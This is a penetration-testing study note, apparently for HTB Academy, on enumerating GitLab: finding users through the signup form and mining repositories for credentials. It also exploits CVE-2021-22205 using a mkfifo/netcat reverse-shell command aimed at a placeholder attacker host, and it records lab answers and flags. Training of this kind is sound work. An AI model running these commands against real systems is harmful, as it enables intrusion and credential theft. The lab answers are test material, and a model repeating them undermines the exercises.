---
tags:
  - cpts
  - penetration-testing
  - gitlab
  - web-enumeration
  - rce
  - cve-2021-22205
date: "2026-08-14"
status: complete
difficulty: medium
---

# 🦊 GitLab Discovery & Enumeration

> [!ABSTRACT] Objective
> Discover GitLab instances, enumerate version information, and extract sensitive data from repositories including credentials and configuration files.

> [!INFO] Overview
> GitLab is a web-based Git repository hosting tool with wiki, issue tracking, and CI/CD capabilities. It often contains **sensitive data**, **hardcoded credentials**, **SSH keys**, and **configuration files** in public or internal repositories.
> 
> **Critical Insight:** Many organizations set repositories to **"Internal"**, mistakenly believing this restricts access to employees only. In GitLab, "Internal" means **any logged-in user** can view it. If open registration is enabled, you can create an account and instantly access these "Internal" secrets.

---

## 🧪 HTB Academy Lab Solutions

> [!SUCCESS] Lab 1: Version Enumeration
> **Question:** "Enumerate the GitLab instance at http://gitlab.inlanefreight.local. What is the version number?"
> 
> **Target:** `gitlab.inlanefreight.local`

> [!EXAMPLE] Setup & Access
> ```bash
> # Add vHost to hosts file
> echo "10.129.201.88 gitlab.inlanefreight.local" >> /etc/hosts
> 
> # Access GitLab instance
> # URL: http://gitlab.inlanefreight.local
> ```

> [!CHECK] Version Discovery Methods
> 1. **Register account** (if allowed) → Navigate to `/help` page (shows version).
> 2. **Public projects exploration** → Check `/explore` for accessible repos which might leak version info in footers or metadata.
> 3. **Low-risk version detection** techniques (e.g., specific error pages or asset hashes).
> 
> **HTB Answer:** `13.10.2`

> [!SUCCESS] Lab 2: Credential Discovery
> **Question:** "Find the PostgreSQL database password in the example project."

> [!CHECK] Repository Investigation Methodology
> 4. **Browse public projects** via `/explore`.
> 5. **Check "Inlanefreight dev" project**.
> 6. **Search through files** for configuration data (e.g., `database.yml`, `.env`, `config.php`).
> 7. **Check commit history** (`git log`) for accidentally committed credentials that were later removed.
> 
> **Found in:** Configuration file or environment setup.
> **HTB Answer:** `postgres`

---

## 🔍 Discovery Techniques

> [!CHECK] 1. GitLab Detection Indicators
> - `/users/sign_in` (Login page with GitLab logo)
> - `/explore` (Public projects page)
> - `/help` (Version info - usually requires auth)
> - **Nmap Fingerprint:** Often runs on non-standard ports like `8081`, `8929`, or `3000`.

> [!ATTENTION] 2. User Enumeration (The Signup Oracle)
> Even if registration is disabled, the signup form often leaks valid users.
> - **Endpoint:** `/users/sign_up`
> - **Technique:** Submit `admin` or `root`.
> - **Indicator:** If you get *"Username is already taken"*, the user exists.
> - **Email Enum:** Submit `user@target.com`. If you get *"Email has already been taken"*, the email is valid.

> [!CHECK] 3. Repository Mining
> - **Public repos:** Check `/explore` immediately.
> - **Search functionality:** Use the global search bar for keywords like `password`, `secret`, `api_key`, `token`.
> - **Snippets:** Check `/explore/snippets`. Developers often use snippets as personal notepads for quick scripts or connection strings, forgetting that "Internal" snippets are visible to any logged-in user.
> - **Commit history:** Always check previous commits for deleted secrets.

---

## 💎 Common Findings

> [!CHECK] Sensitive Data Sources
> - 🔑 **Configuration files** (`database.yml`, `config.php`, `settings.py`)
> - 🔐 **Environment variables** (`.env` files - **Goldmine**)
> - 🗝️ **SSH private keys** (`id_rsa`, `id_ed25519`)
> - 📧 **API keys and tokens** (AWS, Stripe, Slack webhooks)
> - 🔒 **Hardcoded passwords** in source code or build scripts

> [!CHECK] Attack Vectors
> - **Account registration** → Gain access to "Internal" repos.
> - **Credential reuse** → Use found passwords against SSH, VPN, or other web apps.
> - **SSH key usage** → If you find an `id_rsa`, try `ssh -i id_rsa user@target`.
> - **CI/CD Pipeline Abuse** → If you have write access (or can fork), inject a reverse shell into `.gitlab-ci.yml`.

---

## ⚔️ HTB Academy Attacking Labs

> [!SUCCESS] Lab 3: User Enumeration
> **Question:** "Find another valid user on the target GitLab instance."

> [!EXAMPLE] Method: Automated User Enumeration
> ```bash
> # Download GitLab user enumeration script
> searchsploit -m ruby/webapps/49821.sh
> 
> # Run user enumeration
> ./49821.sh --url http://gitlab.inlanefreight.local:8081 --userlist /opt/useful/SecLists/Usernames/cirt-default-usernames.txt | grep exists
> 
> # Result: [+] The username DEMO exists!
> ```
> **HTB Answer:** `DEMO`

> [!SUCCESS] Lab 4: Authenticated RCE
> **Question:** "Gain remote code execution on the GitLab instance. Submit the flag in the directory you land in."

> [!BUG] Method: CVE-2021-22205 (ExifTool RCE)
> **Vulnerability:** GitLab versions 11.9 through 13.10.2 are vulnerable to RCE via ExifTool when uploading maliciously crafted image files (DjVu/HEIC).
> 
> ```bash
> # Download RCE exploit
> searchsploit -m ruby/webapps/49951.py
> 
> # Start listener
> nc -nvlp 9001
> 
> # Execute RCE (requires valid account: HTBAcademy:password123)
> python3 49951.py -t http://gitlab.inlanefreight.local:8081 -u HTBAcademy -p password123 -c 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc PWNIP PWNPO >/tmp/f'
> ```
> 
> **In reverse shell:**
> ```bash
> cat flag_gitlab.txt
> ```
> **HTB Answer:** `s3cure_y0ur_Rep0s!`

---

## 📋 Attack Summary

> [!INFO] Key Vulnerabilities
> - **User Enumeration:** Registration page validation logic leaks valid usernames/emails.
> - **CVE-2021-22205:** Authenticated RCE via ExifTool metadata parsing (affects 11.9 - 13.10.2).
> - **Self-Registration:** Often enabled by default, allowing access to "Internal" repositories.

> [!CHECK] The GitLab Attack Chain
> 1. **User enumeration** → Find valid accounts via `/users/sign_up` or scripts.
> 2. **Account creation** → Register if allowed to unlock "Internal" repos.
> 3. **Repository mining** → Extract credentials, SSH keys, and API tokens from code/history.
> 4. **RCE exploitation** → Use CVE-2021-22205 or abuse CI/CD pipelines for command execution.

> [!TLDR] Pro Tip
> Always check both **public repos** (`/explore`) and try to **register** for internal access. Many GitLab instances allow open registration, which instantly reveals a treasure trove of sensitive "Internal" repositories that admins mistakenly thought were private. Also, never forget to check **GitLab Snippets**—they are often overlooked but contain hardcoded creds.